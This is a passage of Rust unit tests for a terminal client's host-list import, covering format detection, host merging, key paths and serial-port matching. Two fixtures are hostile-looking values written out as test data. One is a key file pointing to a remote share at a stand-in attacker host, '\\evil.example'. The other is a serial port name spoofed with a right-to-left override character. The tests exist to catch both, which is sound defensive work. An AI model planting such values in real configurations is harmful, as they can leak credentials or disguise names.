            folder = "Work"
            address = "web.example"
            [[host]]
            name = "new"
            address = "new.example"
            safe = true
            look_at_start = true
            [[host]]
            name = "bad"
            address = "a"
            port = 70000
            [[host]]
            name = "share"
            address = "b"
            key_file = '\\evil.example\share\key'
        "#;
        let wide: Vec<u8> = std::iter::once(0xfeff)
            .chain(text.encode_utf16())
            .flat_map(u16::to_le_bytes)
            .collect();
        assert!(is_host_list(text.as_bytes()) && is_host_list(&wide));
        assert_eq!(read_host_list(&wide).unwrap().library.hosts.len(), 4);
        let setup = read_host_list(text.as_bytes()).unwrap();
        assert_eq!((setup.skipped.len(), setup.keys_elsewhere), (1, 1));
        let counts = setup.compare_hosts(&here);
        assert_eq!((counts.new, counts.other, counts.same), (2, 1, 1));
        let settings = Settings {
            font_size: 17.0,
            commands: vec!["uptime".into()],
            ..Settings::default()
        };
        assert_eq!(setup.settings_for(&settings), settings);

        setup.merge_hosts(&mut here, false);
        assert_eq!(here.by_title("db").unwrap().user, "me");
        let new = here.by_title("new").unwrap();
        assert!(!new.safe && !new.look_at_start);
        setup.merge_hosts(&mut here, true);
        let db = here.by_title("db").unwrap();
        assert_eq!((db.user.as_str(), db.safe), ("root", true));
        // The file says nothing about how tags are, so they stay, and removed ones stay away.
        assert_eq!(here.tags(), [red]);
        let mut empty = Library::default();
        setup.merge_hosts(&mut empty, false);
        assert_eq!(empty.tags(), Library::default().tags());
    }

    #[test]
    fn the_own_list_of_hosts_has_nothing_new() {
        let here = library(&[
            Host {
                safe: true,
                tag: "customer".into(),
                ..host("web", "Work")
            },
            host("db", "Work"),
        ]);
        let text = toml::to_string_pretty(&here).unwrap();
        assert!(is_host_list(text.as_bytes()), "{text}");
        let setup = read_host_list(text.as_bytes()).unwrap();
        let (hosts, tags) = (setup.compare_hosts(&here), setup.compare_tags(&here));
        assert_eq!((hosts.same, hosts.new + hosts.other), (2, 0));
        assert_eq!((tags.same, tags.new + tags.other), (4, 0));
    }

    #[test]
    fn other_files_are_no_lists_of_hosts() {
        let setup = write(&library(&[host("a", "")]), &Settings::default(), &[]).unwrap();
        for other in [
            &setup,
            "[web]\nhost ansible_host=10.0.0.1",
            "name,address\nhost,10.0.0.1",
            "Host web\n  HostName 10.0.0.1",
            "[Bookmarks]\nSubRep=",
        ] {
            assert!(!is_host_list(other.as_bytes()), "{other}");
        }
        let broken = b"[[host]]\naddress = \"a\"\nuser = \"b\n";
        assert!(is_host_list(broken));
        let said = read_host_list(broken).unwrap_err();
        assert!(said.contains("in line 3"), "{said}");
    }

    #[test]
    fn other_files_are_no_setups() {
        assert!(!is_setup(b"name,address\nsetup,10.0.0.1"));
        assert!(!is_setup(b"[Bookmarks]\nsetup = 1"));
        let newer = read(b"setup = 3\nfuture = true").unwrap_err();
        assert!(newer.contains("newer"), "{newer}");
        assert!(read(b"setup = 1\nhosts = 4").is_err());
    }

    #[test]
    fn a_key_path_the_way_of_windows_is_found_in_the_home_folder() {
        let home = std::env::home_dir().unwrap();
        let dir = tempfile::tempdir_in(&home).unwrap();
        std::fs::write(dir.path().join("key"), "k").unwrap();
        let name = dir.path().file_name().unwrap().to_str().unwrap();
        let with = |key_file: String| Host {
            key_file,
            ..host("a", "")
        };
        let hosts = [
            with(format!(r"~\{name}\key")),
            with(format!("~/{name}/key")),
            with(format!(r"~\{name}\gone")),
        ];
        assert_eq!(missing_keys(&hosts.iter().collect::<Vec<_>>()), 1);
    }

    #[test]
    fn serial_hosts_are_checked_and_matched_by_port_in_setup() {
        let mut bad = Library::default();
        bad.put(Host {
            name: "spoof".into(),
            protocol: Protocol::Serial,
            serial: Some(crate::SerialSettings {
                port: "COM3\u{202e}txt".into(),
                ..Default::default()
            }),
            ..Host::default()
        });
        let text = write(&bad, &Settings::default(), &[]).unwrap();
        let parsed = read(text.as_bytes()).unwrap();
        assert!(parsed.library.hosts().is_empty());
        assert_eq!(parsed.skipped, ["spoof"]);

        // Two distinct serial hosts that happen to share numeric ID 1 on different ports are new.
        let mut here = Library::default();
        here.put(Host {
            name: "board-a".into(),
            protocol: Protocol::Serial,
            serial: Some(crate::SerialSettings {
                port: "COM3".into(),
                ..Default::default()
            }),
            ..Host::default()
        });
        let mut incoming = Library::default();
        incoming.put(Host {
            name: "board-b".into(),
            protocol: Protocol::Serial,
            serial: Some(crate::SerialSettings {
                port: "COM4".into(),
                ..Default::default()
            }),
            ..Host::default()
        });
        let setup = through(&incoming, &Settings::default(), &[]);
        assert_eq!(setup.compare_hosts(&here).new, 1);
        assert_eq!(setup.compare_hosts(&here).other, 0);

        // Same name, different folder, different port must NOT be treated as the same device.
        let mut here = Library::default();
        here.put(Host {
            name: "Board".into(),
            folder: "Lab-A".into(),
            protocol: Protocol::Serial,
            serial: Some(crate::SerialSettings {
                port: "COM3".into(),
                ..Default::default()
            }),
            ..Host::default()
        });
        let mut incoming = Library::default();
        incoming.put(Host {
            name: "Board".into(),
            folder: "Lab-B".into(),
            protocol: Protocol::Serial,
            serial: Some(crate::SerialSettings {
                port: "COM4".into(),
                ..Default::default()
            }),
            ..Host::default()
        });
        let setup = through(&incoming, &Settings::default(), &[]);
        assert_eq!(
            setup.compare_hosts(&here),
            Count {
                new: 1,
                other: 0,
                same: 0
            }
        );

        // Same name and Windows COM port (case / `\\.\` normalized) moved to another folder matches.
        let mut moved = Library::default();
        moved.put(Host {
            name: "Board".into(),
            folder: "Lab-B".into(),
            protocol: Protocol::Serial,
            serial: Some(crate::SerialSettings {
                port: r"\\.\com3".into(),
                ..Default::default()
            }),
            ..Host::default()
        });
        let setup = through(&moved, &Settings::default(), &[]);
        assert_eq!(
            setup.compare_hosts(&here),
            Count {
                new: 0,
                other: 1,
                same: 0
            }
        );

        // Linux device paths are case-sensitive: `/dev/ttyUSB0` vs `/dev/ttyusb0` are distinct.
        let mut linux_here = Library::default();
        linux_here.put(Host {
            name: "Board".into(),
            folder: "Lab-A".into(),
            protocol: Protocol::Serial,
            serial: Some(crate::SerialSettings {
                port: "/dev/ttyUSB0".into(),
                ..Default::default()
            }),
            ..Host::default()
        });
        let mut linux_other = Library::default();
        linux_other.put(Host {
            name: "Board".into(),
            folder: "Lab-B".into(),
            protocol: Protocol::Serial,
            serial: Some(crate::SerialSettings {
                port: "/dev/ttyusb0".into(),
                ..Default::default()
            }),
            ..Host::default()
        });
        let setup = through(&linux_other, &Settings::default(), &[]);
        assert_eq!(
            setup.compare_hosts(&linux_here),
            Count {
                new: 1,
                other: 0,
                same: 0
            }
        );

        // Legacy empty-port serial hosts in different folders do not falsely collide.
        let mut empty_here = Library::default();
        empty_here.put(Host {
            name: "Legacy".into(),
            folder: "Lab-A".into(),
            protocol: Protocol::Serial,
            serial: Some(crate::SerialSettings::default()),
            ..Host::default()
        });
        let mut empty_other = Library::default();
        empty_other.put(Host {
            name: "Legacy".into(),
            folder: "Lab-B".into(),
            protocol: Protocol::Serial,
            serial: Some(crate::SerialSettings::default()),
            ..Host::default()
        });
        let setup = through(&empty_other, &Settings::default(), &[]);
        assert_eq!(
            setup.compare_hosts(&empty_here),
            Count {
                new: 1,
                other: 0,
                same: 0
            }
        );
    }
}
